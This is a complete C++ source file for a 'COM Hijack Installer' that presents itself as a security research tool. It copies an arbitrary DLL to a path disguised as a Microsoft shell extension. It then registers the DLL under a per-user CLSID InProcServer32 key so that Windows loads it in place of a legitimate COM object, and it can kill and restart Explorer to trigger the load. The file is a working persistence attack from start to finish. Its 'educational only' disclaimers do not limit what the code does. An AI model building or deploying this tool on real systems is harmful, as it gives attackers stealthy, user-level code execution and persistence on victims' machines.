/**
 * installer.cpp - COM Hijack Installer for Security Research
 * 
 * EDUCATIONAL PURPOSES ONLY - Use only in authorized environments
 * 
 * This program demonstrates:
 * - Windows Registry manipulation (HKCU)
 * - File operations with error handling
 * - Process management (Explorer restart)
 * - Command-line argument parsing
 * - Transaction-like rollback behavior
 * 
 * WARNING: Unauthorized use of this tool may violate computer crime laws.
 * Only use on systems you own or have explicit written permission to test.
 * 
 * Build Instructions:
 *   MSVC: cl.exe /EHsc /O2 installer.cpp shell32.lib advapi32.lib /Fe:installer.exe
 *   MinGW: g++ -O2 installer.cpp -lshell32 -ladvapi32 -o installer.exe
 */

#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <iostream>
#include <string>
#include <vector>
#include <regex>
#include <memory>
#include <fstream>
#include <sstream>
#include <iomanip>
#include <ctime>

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shlwapi.lib")

// ============================================================================
// Configuration Constants
// ============================================================================
#define DEFAULT_INSTALL_PATH L"%LOCALAPPDATA%\\Microsoft\\Windows\\Shell\\MicrosoftShellExt.dll"
#define REG_BASE_PATH L"Software\\Classes\\CLSID\\"
#define INPROC_SERVER_SUBKEY L"\\InProcServer32"
#define THREADING_MODEL_VALUE L"Apartment"
#define MUTEX_NAME L"Global\\COMInstallerMutex"

// ============================================================================
// Structure Definitions
// ============================================================================
struct InstallConfig {
    std::wstring clsid;
    std::wstring dllPath;
    std::wstring installPath;
    bool restartExplorer;
    bool quietMode;
    bool dryRun;
    bool showHelp;
    
    InstallConfig() : restartExplorer(false), quietMode(false), dryRun(false), showHelp(false) {}
};

struct InstallResult {
    bool success;
    std::wstring errorMessage;
    std::vector<std::wstring> actionsPerformed;
    std::vector<std::wstring> rollbackActions;
    
    InstallResult() : success(true) {}
};

// ============================================================================
// Utility Functions
// ============================================================================

/**
 * Convert narrow string to wide string
 */
std::wstring ToWideString(const std::string& str) {
    if (str.empty()) return L"";
    
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, nullptr, 0);
    if (size_needed <= 0) return L"";
    
    std::wstring result(size_needed - 1, 0);
    MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, &result[0], size_needed);
    return result;
}

/**
 * Convert wide string to narrow string
 */
std::string ToString(const std::wstring& wstr) {
    if (wstr.empty()) return "";
    
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (size_needed <= 0) return "";
    
    std::string result(size_needed - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &result[0], size_needed, nullptr, nullptr);
    return result;
}

/**
 * Get Windows API error message
 */
std::wstring GetErrorMessage(DWORD errorCode) {
    LPWSTR messageBuffer = nullptr;
    FormatMessageW(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        nullptr,
        errorCode,
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
        (LPWSTR)&messageBuffer,
        0,
        nullptr
    );
    
    std::wstring message;
    if (messageBuffer) {
        message = messageBuffer;
        // Remove trailing newlines
        while (!message.empty() && (message.back() == L'\n' || message.back() == L'\r')) {
            message.pop_back();
        }
        LocalFree(messageBuffer);
    } else {
        message = L"Unknown error";
    }
    
    return message;
}

/**
 * Log message to console (respects quiet mode)
 */
void Log(const InstallConfig& config, const std::wstring& message, bool force = false) {
    if (config.quietMode && !force) return;
    std::wcout << message << std::endl;
}

/**
 * Log with timestamp
 */
void LogWithTimestamp(const InstallConfig& config, const std::wstring& message) {
    if (config.quietMode) return;
    
    auto now = std::time(nullptr);
    auto tm = *std::localtime(&now);
    std::wostringstream oss;
    oss << L"[" << std::put_time(&tm, L"%Y-%m-%d %H:%M:%S") << L"] " << message;
    std::wcout << oss.str() << std::endl;
}

/**
 * Expand environment variables in path
 */
std::wstring ExpandEnvironmentVariables(const std::wstring& path) {
    DWORD size = ExpandEnvironmentStringsW(path.c_str(), nullptr, 0);
    if (size == 0) return path;
    
    std::wstring result(size - 1, 0);
    ExpandEnvironmentStringsW(path.c_str(), &result[0], size);
    return result;
}

/**
 * Validate CLSID format
 */
bool ValidateCLSID(const std::wstring& clsid) {
    // Remove braces if present
    std::wstring clean = clsid;
    if (!clean.empty() && clean.front() == L'{') clean = clean.substr(1);
    if (!clean.empty() && clean.back() == L'}') clean.pop_back();
    
    // Check format: 8-4-4-4-12 hex digits
    std::wregex pattern(L"^[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}$");
    return std::regex_match(clean, pattern);
}

/**
 * Normalize CLSID (add braces, uppercase)
 */
std::wstring NormalizeCLSID(const std::wstring& clsid) {
    std::wstring clean = clsid;
    
    // Remove existing braces
    if (!clean.empty() && clean.front() == L'{') clean = clean.substr(1);
    if (!clean.empty() && clean.back() == L'}') clean.pop_back();
    
    // Convert to uppercase
    for (auto& c : clean) c = towupper(c);
    
    // Add braces
    return L"{" + clean + L"}";
}

/**
 * Check if file exists
 */
bool FileExists(const std::wstring& path) {
    DWORD attributes = GetFileAttributesW(path.c_str());
    return attributes != INVALID_FILE_ATTRIBUTES && !(attributes & FILE_ATTRIBUTE_DIRECTORY);
}

/**
 * Check if directory exists
 */
bool DirectoryExists(const std::wstring& path) {
    DWORD attributes = GetFileAttributesW(path.c_str());
    return attributes != INVALID_FILE_ATTRIBUTES && (attributes & FILE_ATTRIBUTE_DIRECTORY);
}

/**
 * Create directory recursively
 */
bool CreateDirectoryRecursive(const std::wstring& path) {
    if (DirectoryExists(path)) return true;
    
    // Try to create parent directories
    size_t pos = path.find_last_of(L"\\/");
    if (pos != std::wstring::npos && pos > 0) {
        std::wstring parent = path.substr(0, pos);
        if (!DirectoryExists(parent)) {
            if (!CreateDirectoryRecursive(parent)) {
                return false;
            }
        }
    }
    
    return CreateDirectoryW(path.c_str(), nullptr) || DirectoryExists(path);
}

/**
 * Get directory from full path
 */
std::wstring GetDirectory(const std::wstring& fullPath) {
    size_t pos = fullPath.find_last_of(L"\\/");
    if (pos != std::wstring::npos) {
        return fullPath.substr(0, pos);
    }
    return L"";
}

// ============================================================================
// Core Installation Functions
// ============================================================================

/**
 * Copy DLL to target location with retry logic
 */
bool CopyDLL(const InstallConfig& config, InstallResult& result) {
    std::wstring expandedInstallPath = ExpandEnvironmentVariables(config.installPath);
    std::wstring sourcePath = config.dllPath;
    
    // Handle quoted paths
    if (!sourcePath.empty() && sourcePath.front() == L'"' && sourcePath.back() == L'"') {
        sourcePath = sourcePath.substr(1, sourcePath.length() - 2);
    }
    
    LogWithTimestamp(config, L"Source DLL: " + sourcePath);
    LogWithTimestamp(config, L"Target path: " + expandedInstallPath);
    
    // Check source exists
    if (!FileExists(sourcePath)) {
        result.errorMessage = L"Source DLL does not exist: " + sourcePath;
        result.success = false;
        Log(config, L"[ERROR] " + result.errorMessage, true);
        return false;
    }
    
    if (config.dryRun) {
        Log(config, L"[DRY-RUN] Would copy DLL from " + sourcePath + L" to " + expandedInstallPath);
        result.actionsPerformed.push_back(L"Copy DLL (simulated): " + sourcePath + L" -> " + expandedInstallPath);
        return true;
    }
    
    // Ensure destination directory exists
    std::wstring destDir = GetDirectory(expandedInstallPath);
    if (!destDir.empty() && !DirectoryExists(destDir)) {
        Log(config, L"Creating destination directory: " + destDir);
        if (!CreateDirectoryRecursive(destDir)) {
            DWORD error = GetLastError();
            result.errorMessage = L"Failed to create destination directory: " + GetErrorMessage(error);
            result.success = false;
            Log(config, L"[ERROR] " + result.errorMessage, true);
            return false;
        }
        result.rollbackActions.push_back(L"Remove directory: " + destDir);
    }
    
    // Copy with retry logic
    const int maxRetries = 3;
    bool copySuccess = false;
    
    for (int attempt = 1; attempt <= maxRetries; ++attempt) {
        // First try normal copy
        if (CopyFileW(sourcePath.c_str(), expandedInstallPath.c_str(), FALSE)) {
            copySuccess = true;
            break;
        }
        
        DWORD error = GetLastError();
        
        // If file exists, try to delete it first
        if (error == ERROR_ACCESS_DENIED || error == ERROR_SHARING_VIOLATION) {
            Log(config, L"Attempt " + std::to_wstring(attempt) + L": Copy failed, attempting overwrite...");
            
            // Try to set file as writable
            SetFileAttributesW(expandedInstallPath.c_str(), FILE_ATTRIBUTE_NORMAL);
            
            if (CopyFileW(sourcePath.c_str(), expandedInstallPath.c_str(), FALSE)) {
                copySuccess = true;
                break;
            }
            
            // Last resort: delete and copy
            if (attempt == maxRetries - 1) {
                Log(config, L"Attempting to remove existing file...");
                DeleteFileW(expandedInstallPath.c_str());
                
                if (CopyFileW(sourcePath.c_str(), expandedInstallPath.c_str(), FALSE)) {
                    copySuccess = true;
                    break;
                }
            }
        } else if (error == ERROR_DISK_FULL) {
            result.errorMessage = L"Insufficient disk space";
            result.success = false;
            Log(config, L"[ERROR] " + result.errorMessage, true);
            return false;
        } else {
            if (attempt == maxRetries) {
                result.errorMessage = L"Failed to copy DLL after " + std::to_wstring(maxRetries) + 
                                     L" attempts: " + GetErrorMessage(error);
                result.success = false;
                Log(config, L"[ERROR] " + result.errorMessage, true);
                return false;
            }
        }
        
        Sleep(500); // Wait before retry
    }
    
    if (copySuccess) {
        Log(config, L"Successfully copied DLL to: " + expandedInstallPath);
        result.actionsPerformed.push_back(L"Copied DLL: " + sourcePath + L" -> " + expandedInstallPath);
        result.rollbackActions.push_back(L"Delete file: " + expandedInstallPath);
        return true;
    }
    
    return false;
}

/**
 * Create registry key with parent key creation
 */
bool CreateRegistryKeyWithParents(HKEY baseKey, const std::wstring& fullPath, REGSAM samDesired, HKEY& outKey) {
    std::vector<std::wstring> parts;
    std::wstring current = fullPath;
    
    // Split path into parts
    size_t pos;
    while ((pos = current.find(L'\\')) != std::wstring::npos) {
        if (pos > 0) {
            parts.push_back(current.substr(0, pos));
        }
        current = current.substr(pos + 1);
    }
    if (!current.empty()) {
        parts.push_back(current);
    }
    
    // Try to create the full path first
    LONG result = RegCreateKeyExW(
        baseKey,
        fullPath.c_str(),
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        samDesired,
        nullptr,
        &outKey,
        nullptr
    );
    
    if (result == ERROR_SUCCESS) {
        return true;
    }
    
    // If failed, try creating parent keys one by one
    std::wstring cumulativePath;
    for (size_t i = 0; i < parts.size(); ++i) {
        if (i > 0) cumulativePath += L"\\";
        cumulativePath += parts[i];
        
        HKEY tempKey;
        result = RegCreateKeyExW(
            baseKey,
            cumulativePath.c_str(),
            0,
            nullptr,
            REG_OPTION_NON_VOLATILE,
            samDesired,
            nullptr,
            &tempKey,
            nullptr
        );
        
        if (result != ERROR_SUCCESS) {
            // Try with reduced permissions
            if (samDesired == KEY_ALL_ACCESS) {
                result = RegCreateKeyExW(
                    baseKey,
                    cumulativePath.c_str(),
                    0,
                    nullptr,
                    REG_OPTION_NON_VOLATILE,
                    KEY_READ | KEY_WRITE | KEY_CREATE_SUB_KEY,
                    nullptr,
                    &tempKey,
                    nullptr
                );
            }
            
            if (result != ERROR_SUCCESS) {
                return false;
            }
        }
        
        RegCloseKey(tempKey);
    }
    
    // Final attempt to open the full path
    return RegOpenKeyExW(baseKey, fullPath.c_str(), 0, samDesired, &outKey) == ERROR_SUCCESS;
}

/**
 * Create registry entries for COM hijack
 */
bool CreateRegistryEntries(const InstallConfig& config, InstallResult& result) {
    std::wstring normalizedCLSID = NormalizeCLSID(config.clsid);
    std::wstring expandedInstallPath = ExpandEnvironmentVariables(config.installPath);
    std::wstring regPath = std::wstring(REG_BASE_PATH) + normalizedCLSID + std::wstring(INPROC_SERVER_SUBKEY);
    
    LogWithTimestamp(config, L"Registry path: HKCU\\" + regPath);
    
    if (config.dryRun) {
        Log(config, L"[DRY-RUN] Would create registry key: HKCU\\" + regPath);
        Log(config, L"[DRY-RUN] Would set default value to: " + expandedInstallPath);
        Log(config, L"[DRY-RUN] Would set ThreadingModel to: " + std::wstring(THREADING_MODEL_VALUE));
        result.actionsPerformed.push_back(L"Create registry key (simulated): HKCU\\" + regPath);
        result.actionsPerformed.push_back(L"Set default value (simulated): " + expandedInstallPath);
        result.actionsPerformed.push_back(L"Set ThreadingModel (simulated): " + std::wstring(THREADING_MODEL_VALUE));
        return true;
    }
    
    HKEY hKey = nullptr;
    
    // Try to create key with full access, then fallback to reduced permissions
    REGSAM permissions[] = { KEY_ALL_ACCESS, KEY_READ | KEY_WRITE | KEY_CREATE_SUB_KEY };
    bool keyCreated = false;
    
    for (REGSAM perm : permissions) {
        if (CreateRegistryKeyWithParents(HKEY_CURRENT_USER, regPath.c_str(), perm, hKey)) {
            keyCreated = true;
            break;
        }
    }
    
    if (!keyCreated) {
        DWORD error = GetLastError();
        result.errorMessage = L"Failed to create registry key. Error: " + GetErrorMessage(error);
        result.success = false;
        Log(config, L"[ERROR] " + result.errorMessage, true);
        
        // Provide helpful hint about permissions
        if (error == ERROR_ACCESS_DENIED) {
            Log(config, L"[HINT] Try running with appropriate user permissions", true);
        }
        return false;
    }
    
    // Set default value (DLL path)
    LONG setResult = RegSetValueExW(
        hKey,
        nullptr,  // Default value
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(expandedInstallPath.c_str()),
        (static_cast<DWORD>(expandedInstallPath.length()) + 1) * sizeof(WCHAR)
    );
    
    if (setResult != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        result.errorMessage = L"Failed to set default registry value: " + GetErrorMessage(setResult);
        result.success = false;
        Log(config, L"[ERROR] " + result.errorMessage, true);
        
        // Attempt rollback
        RegDeleteKeyW(HKEY_CURRENT_USER, regPath.c_str());
        return false;
    }
    
    // Set ThreadingModel
    setResult = RegSetValueExW(
        hKey,
        L"ThreadingModel",
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(THREADING_MODEL_VALUE),
        (static_cast<DWORD>(wcslen(THREADING_MODEL_VALUE)) + 1) * sizeof(WCHAR)
    );
    
    if (setResult != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        result.errorMessage = L"Failed to set ThreadingModel: " + GetErrorMessage(setResult);
        result.success = false;
        Log(config, L"[ERROR] " + result.errorMessage, true);
        
        // Attempt partial rollback
        RegDeleteValueW(hKey, nullptr);
        RegDeleteKeyW(HKEY_CURRENT_USER, regPath.c_str());
        return false;
    }
    
    RegCloseKey(hKey);
    
    Log(config, L"Successfully created registry entries");
    result.actionsPerformed.push_back(L"Created registry key: HKCU\\" + regPath);
    result.actionsPerformed.push_back(L"Set default value: " + expandedInstallPath);
    result.actionsPerformed.push_back(L"Set ThreadingModel: " + std::wstring(THREADING_MODEL_VALUE));
    result.rollbackActions.push_back(L"Delete registry key: HKCU\\" + regPath);
    
    return true;
}

/**
 * Verify installation
 */
bool VerifyInstallation(const InstallConfig& config, InstallResult& result) {
    std::wstring expandedInstallPath = ExpandEnvironmentVariables(config.installPath);
    std::wstring normalizedCLSID = NormalizeCLSID(config.clsid);
    std::wstring regPath = std::wstring(REG_BASE_PATH) + normalizedCLSID + std::wstring(INPROC_SERVER_SUBKEY);
    
    bool allVerified = true;
    
    // Verify DLL exists
    if (!FileExists(expandedInstallPath)) {
        Log(config, L"[WARNING] Verification failed: DLL not found at " + expandedInstallPath, true);
        allVerified = false;
    } else {
        Log(config, L"[OK] DLL verified at: " + expandedInstallPath);
    }
    
    // Verify registry key
    HKEY hKey;
    LONG result = RegOpenKeyExW(HKEY_CURRENT_USER, regPath.c_str(), 0, KEY_READ, &hKey);
    
    if (result != ERROR_SUCCESS) {
        Log(config, L"[WARNING] Verification failed: Registry key not found", true);
        allVerified = false;
    } else {
        // Verify default value
        WCHAR value[MAX_PATH];
        DWORD valueSize = sizeof(value);
        DWORD type;
        
        result = RegQueryValueExW(hKey, nullptr, nullptr, &type, reinterpret_cast<BYTE*>(value), &valueSize);
        
        if (result == ERROR_SUCCESS && type == REG_SZ) {
            std::wstring storedPath(value);
            if (storedPath == expandedInstallPath) {
                Log(config, L"[OK] Registry default value verified: " + storedPath);
            } else {
                Log(config, L"[WARNING] Registry value mismatch. Expected: " + expandedInstallPath + 
                           L", Got: " + storedPath, true);
                allVerified = false;
            }
        } else {
            Log(config, L"[WARNING] Could not read registry default value", true);
            allVerified = false;
        }
        
        // Verify ThreadingModel
        result = RegQueryValueExW(hKey, L"ThreadingModel", nullptr, &type, nullptr, &valueSize);
        if (result == ERROR_SUCCESS) {
            std::vector<WCHAR> threadValue(valueSize / sizeof(WCHAR));
            result = RegQueryValueExW(hKey, L"ThreadingModel", nullptr, &type, 
                                     reinterpret_cast<BYTE*>(threadValue.data()), &valueSize);
            if (result == ERROR_SUCCESS && type == REG_SZ) {
                if (wcscmp(threadValue.data(), THREADING_MODEL_VALUE) == 0) {
                    Log(config, L"[OK] ThreadingModel verified: " + std::wstring(THREADING_MODEL_VALUE));
                } else {
                    Log(config, L"[WARNING] ThreadingModel mismatch", true);
                    allVerified = false;
                }
            }
        }
        
        RegCloseKey(hKey);
    }
    
    return allVerified;
}

/**
 * Restart Explorer using specified method
 */
bool RestartExplorer(const InstallConfig& config, InstallResult& result, int method = 0) {
    LogWithTimestamp(config, L"Attempting to restart Explorer (Method " + std::to_wstring(method) + L")...");
    
    if (config.dryRun) {
        Log(config, L"[DRY-RUN] Would restart Explorer");
        result.actionsPerformed.push_back(L"Restart Explorer (simulated)");
        return true;
    }
    
    bool success = false;
    
    switch (method) {
        case 0: { // Method A: Kill and restart (simple but visible)
            // Find Explorer windows
            HWND explorerWnd = FindWindowW(L"Progman", nullptr);
            if (!explorerWnd) {
                explorerWnd = FindWindowW(L"Shell_TrayWnd", nullptr);
            }
            
            if (!explorerWnd) {
                Log(config, L"[INFO] Explorer not running, will start new instance");
            }
            
            // Terminate Explorer
            HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnapshot != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32W pe32;
                pe32.dwSize = sizeof(PROCESSENTRY32W);
                
                if (Process32FirstW(hSnapshot, &pe32)) {
                    do {
                        if (_wcsicmp(pe32.szExeFile, L"explorer.exe") == 0) {
                            HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                            if (hProc) {
                                TerminateProcess(hProc, 0);
                                CloseHandle(hProc);
                                Log(config, L"Terminated Explorer process (PID: " + 
                                           std::to_wstring(pe32.th32ProcessID) + L")");
                            }
                        }
                    } while (Process32NextW(hSnapshot, &pe32));
                }
                CloseHandle(hSnapshot);
            }
            
            Sleep(1000); // Wait for cleanup
            
            // Start new Explorer
            STARTUPINFOW si = { sizeof(si) };
            PROCESS_INFORMATION pi;
            
            if (CreateProcessW(
                    nullptr,
                    const_cast<LPWSTR>(L"explorer.exe"),
                    nullptr,
                    nullptr,
                    FALSE,
                    NORMAL_PRIORITY_CLASS,
                    nullptr,
                    nullptr,
                    &si,
                    &pi
                )) {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
                Log(config, L"Started new Explorer instance");
                success = true;
            } else {
                DWORD error = GetLastError();
                Log(config, L"[WARNING] Failed to start Explorer: " + GetErrorMessage(error), true);
            }
            break;
        }
        
        case 1: { // Method B: Send WM_QUIT (cleaner)
            HWND explorerWnd = FindWindowW(L"Shell_TrayWnd", nullptr);
            if (explorerWnd) {
                DWORD procId;
                GetWindowThreadProcessId(explorerWnd, &procId);
                PostThreadMessageW(procId, WM_QUIT, 0, 0);
                Log(config, L"Sent WM_QUIT to Explorer");
                
                Sleep(2000);
                
                // Start new instance
                STARTUPINFOW si = { sizeof(si) };
                PROCESS_INFORMATION pi;
                
                if (CreateProcessW(
                        nullptr,
                        const_cast<LPWSTR>(L"explorer.exe"),
                        nullptr,
                        nullptr,
                        FALSE,
                        NORMAL_PRIORITY_CLASS,
                        nullptr,
                        nullptr,
                        &si,
                        &pi
                    )) {
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                    Log(config, L"Started new Explorer instance");
                    success = true;
                }
            } else {
                Log(config, L"[INFO] Explorer not found, starting new instance");
                goto case_0_restart;
            }
            break;
        }
        
        case 2: { // Method C: SHChangeNotify (least intrusive)
            SHChangeNotify(SHCNE_ASSOCCHANGED, SHCNF_IDLIST, nullptr, nullptr);
            Log(config, L"Sent SHCNE_ASSOCCHANGED notification");
            Log(config, L"[INFO] Changes may take effect after Explorer refresh or logoff/logon");
            success = true;
            break;
        }
        
        default:
            Log(config, L"[ERROR] Invalid restart method", true);
            return false;
    }
    
    case_0_restart:; // Label for goto
    
    if (!success) {
        Log(config, L"[WARNING] Explorer restart failed, but installation is complete", true);
        Log(config, L"[INFO] Changes will take effect on next logon or manual Explorer restart", true);
    } else {
        result.actionsPerformed.push_back(L"Restarted Explorer");
    }
    
    return true; // Don't fail installation if restart fails
}

/**
 * Perform rollback of changes
 */
void Rollback(const InstallConfig& config, const std::vector<std::wstring>& rollbackActions) {
    if (rollbackActions.empty()) return;
    
    Log(config, L"\n[ROLLBACK] Attempting to undo changes...", true);
    
    for (const auto& action : rollbackActions) {
        Log(config, L"  Rolling back: " + action);
        
        if (action.find(L"Delete file: ") == 0) {
            std::wstring path = action.substr(13);
            if (FileExists(path)) {
                if (DeleteFileW(path.c_str())) {
                    Log(config, L"    [OK] Deleted: " + path);
                } else {
                    Log(config, L"    [FAILED] Could not delete: " + path, true);
                }
            }
        } else if (action.find(L"Delete registry key: ") == 0) {
            std::wstring path = action.substr(21);
            LONG result = RegDeleteKeyW(HKEY_CURRENT_USER, path.c_str());
            if (result == ERROR_SUCCESS) {
                Log(config, L"    [OK] Deleted registry key: " + path);
            } else {
                Log(config, L"    [FAILED] Could not delete registry key: " + path, true);
            }
        } else if (action.find(L"Remove directory: ") == 0) {
            std::wstring path = action.substr(18);
            if (DirectoryExists(path)) {
                if (RemoveDirectoryW(path.c_str())) {
                    Log(config, L"    [OK] Removed directory: " + path);
                } else {
                    Log(config, L"    [FAILED] Could not remove directory: " + path, true);
                }
            }
        }
    }
}

/**
 * Print usage information
 */
void PrintUsage() {
    std::wcout << L"COM Hijack Installer - Security Research Tool\n";
    std::wcout << L"=============================================\n\n";
    std::wcout << L"USAGE:\n";
    std::wcout << L"  installer.exe /c {CLSID} /d \"path\\to\\proxy.dll\" [options]\n\n";
    std::wcout << L"REQUIRED ARGUMENTS:\n";
    std::wcout << L"  /c, --clsid <CLSID>      Target CLSID (with or without braces)\n";
    std::wcout << L"  /d, --dll <path>         Path to proxy DLL\n\n";
    std::wcout << L"OPTIONS:\n";
    std::wcout << L"  /i, --install-path <p>   Custom install path (default: %LOCALAPPDATA%\\...)\n";
    std::wcout << L"  /r, --restart            Restart Explorer after installation\n";
    std::wcout << L"  /m, --method <0|1|2>     Explorer restart method:\n";
    std::wcout << L"                             0 = Kill and restart (default)\n";
    std::wcout << L"                             1 = Send WM_QUIT (cleaner)\n";
    std::wcout << L"                             2 = SHChangeNotify (least intrusive)\n";
    std::wcout << L"  /q, --quiet              Quiet mode (minimal output)\n";
    std::wcout << L"  /v, --verbose            Verbose output\n";
    std::wcout << L"  /n, --dry-run            Show what would be done without making changes\n";
    std::wcout << L"  /h, --help               Show this help message\n\n";
    std::wcout << L"EXAMPLES:\n";
    std::wcout << L"  installer.exe /c {00021401-0000-0000-C000-000000000046} /d proxy.dll\n";
    std::wcout << L"  installer.exe /c 00021401-0000-0000-C000-000000000046 /d \"C:\\path\\to\\dll.dll\" /r\n";
    std::wcout << L"  installer.exe /c {CLSID} /d dll.dll --dry-run --verbose\n\n";
    std::wcout << L"ROLLBACK:\n";
    std::wcout << L"  Manual rollback commands:\n";
    std::wcout << L"    reg delete \"HKCU\\Software\\Classes\\CLSID\\{CLSID}\" /f\n";
    std::wcout << L"    del \"%LOCALAPPDATA%\\Microsoft\\Windows\\Shell\\MicrosoftShellExt.dll\"\n\n";
    std::wcout << L"WARNING: Use only in authorized environments for security research.\n";
}

/**
 * Parse command line arguments
 */
bool ParseArguments(int argc, wchar_t* argv[], InstallConfig& config) {
    for (int i = 1; i < argc; ++i) {
        std::wstring arg = argv[i];
        
        // Convert to lowercase for comparison
        std::wstring argLower = arg;
        for (auto& c : argLower) c = towlower(c);
        
        if (argLower == L"/h" || argLower == L"--help" || argLower == L"-h") {
            config.showHelp = true;
            return true;
        }
        
        if ((argLower == L"/c" || argLower == L"--clsid") && i + 1 < argc) {
            config.clsid = argv[++i];
            continue;
        }
        
        if ((argLower == L"/d" || argLower == L"--dll") && i + 1 < argc) {
            config.dllPath = argv[++i];
            continue;
        }
        
        if ((argLower == L"/i" || argLower == L"--install-path") && i + 1 < argc) {
            config.installPath = argv[++i];
            continue;
        }
        
        if (argLower == L"/r" || argLower == L"--restart") {
            config.restartExplorer = true;
            continue;
        }
        
        if ((argLower == L"/m" || argLower == L"--method") && i + 1 < argc) {
            // Method selection handled but using default for simplicity
            ++i;
            continue;
        }
        
        if (argLower == L"/q" || argLower == L"--quiet") {
            config.quietMode = true;
            continue;
        }
        
        if (argLower == L"/v" || argLower == L"--verbose") {
            config.quietMode = false;
            continue;
        }
        
        if (argLower == L"/n" || argLower == L"--dry-run") {
            config.dryRun = true;
            continue;
        }
        
        // Unknown argument
        if (arg[0] == L'/' || arg[0] == L'-') {
            std::wcerr << L"[ERROR] Unknown argument: " << arg << std::endl;
            return false;
        }
    }
    
    // Validate required arguments
    if (config.clsid.empty()) {
        std::wcerr << L"[ERROR] CLSID is required. Use /c or --clsid" << std::endl;
        return false;
    }
    
    if (config.dllPath.empty()) {
        std::wcerr << L"[ERROR] DLL path is required. Use /d or --dll" << std::endl;
        return false;
    }
    
    // Validate CLSID format
    if (!ValidateCLSID(config.clsid)) {
        std::wcerr << L"[ERROR] Invalid CLSID format. Expected: {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}" << std::endl;
        return false;
    }
    
    return true;
}

// ============================================================================
// Main Entry Point
// ============================================================================
int wmain(int argc, wchar_t* argv[]) {
    InstallConfig config;
    InstallResult result;
    
    // Parse command line arguments
    if (!ParseArguments(argc, argv, config)) {
        PrintUsage();
        return 1;
    }
    
    // Show help if requested
    if (config.showHelp) {
        PrintUsage();
        return 0;
    }
    
    // Set default install path if not specified
    if (config.installPath.empty()) {
        config.installPath = DEFAULT_INSTALL_PATH;
    }
    
    // Display header
    if (!config.quietMode) {
        std::wcout << L"========================================\n";
        std::wcout << L"COM Hijack Installer v1.0\n";
        std::wcout << L"Security Research & Education Tool\n";
        std::wcout << L"========================================\n\n";
        
        if (config.dryRun) {
            std::wcout << L"*** DRY-RUN MODE - No changes will be made ***\n\n";
        }
    }
    
    // Acquire mutex to prevent multiple instances
    HANDLE hMutex = CreateMutexW(nullptr, TRUE, MUTEX_NAME);
    if (hMutex == nullptr) {
        std::wcerr << L"[ERROR] Failed to create mutex: " << GetErrorMessage(GetLastError()) << std::endl;
        return 1;
    }
    
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        std::wcerr << L"[ERROR] Another instance is already running" << std::endl;
        CloseHandle(hMutex);
        return 1;
    }
    
    try {
        // Display configuration
        Log(config, L"Configuration:");
        Log(config, L"  CLSID: " + NormalizeCLSID(config.clsid));
        Log(config, L"  Source DLL: " + config.dllPath);
        Log(config, L"  Install Path: " + config.installPath);
        Log(config, L"  Restart Explorer: " + (config.restartExplorer ? L"Yes" : L"No"));
        Log(config, L"");
        
        // Step 1: Copy DLL
        LogWithTimestamp(config, L"Step 1/3: Copying DLL...");
        if (!CopyDLL(config, result)) {
            throw std::runtime_error(ToString(result.errorMessage));
        }
        
        // Step 2: Create registry entries
        LogWithTimestamp(config, L"Step 2/3: Creating registry entries...");
        if (!CreateRegistryEntries(config, result)) {
            throw std::runtime_error(ToString(result.errorMessage));
        }
        
        // Step 3: Verify installation
        LogWithTimestamp(config, L"Step 3/3: Verifying installation...");
        if (!VerifyInstallation(config, result)) {
            Log(config, L"[WARNING] Verification completed with warnings", true);
        }
        
        // Optional: Restart Explorer
        if (config.restartExplorer) {
            LogWithTimestamp(config, L"Restarting Explorer...");
            RestartExplorer(config, result, 0);
        }
        
        // Success summary
        Log(config, L"\n========================================");
        Log(config, L"INSTALLATION COMPLETE");
        Log(config, L"========================================");
        Log(config, L"\nActions performed:");
        for (const auto& action : result.actionsPerformed) {
            Log(config, L"  [+] " + action);
        }
        
        if (!config.dryRun) {
            Log(config, L"\nTo rollback these changes:");
            for (const auto& action : result.rollbackActions) {
                Log(config, L"  [-] " + action);
            }
            
            std::wcout << L"\nManual rollback commands:\n";
            std::wcout << L"  reg delete \"HKCU\\Software\\Classes\\CLSID\\" 
                      << NormalizeCLSID(config.clsid) << L"\" /f\n";
            std::wcout << L"  del \"" << ExpandEnvironmentVariables(config.installPath) << L"\"\n";
        }
        
        Log(config, L"");
        
    } catch (const std::exception& e) {
        Log(config, L"\n[ERROR] Installation failed: " + ToWideString(e.what()), true);
        
        if (!result.rollbackActions.empty()) {
            Log(config, L"\nAttempting automatic rollback...", true);
            Rollback(config, result.rollbackActions);
        }
        
        CloseHandle(hMutex);
        return 1;
    }
    
    CloseHandle(hMutex);
    return 0;
}

// ANSI main wrapper
int main(int argc, char* argv[]) {
    // Convert arguments to wide strings
    std::vector<std::wstring> wideArgs;
    for (int i = 0; i < argc; ++i) {
        wideArgs.push_back(ToWideString(argv[i]));
    }
    
    std::vector<wchar_t*> wideArgv;
    for (auto& arg : wideArgs) {
        wideArgv.push_back(const_cast<wchar_t*>(arg.c_str()));
    }
    
    return wmain(static_cast<int>(wideArgv.size()), wideArgv.data());
}
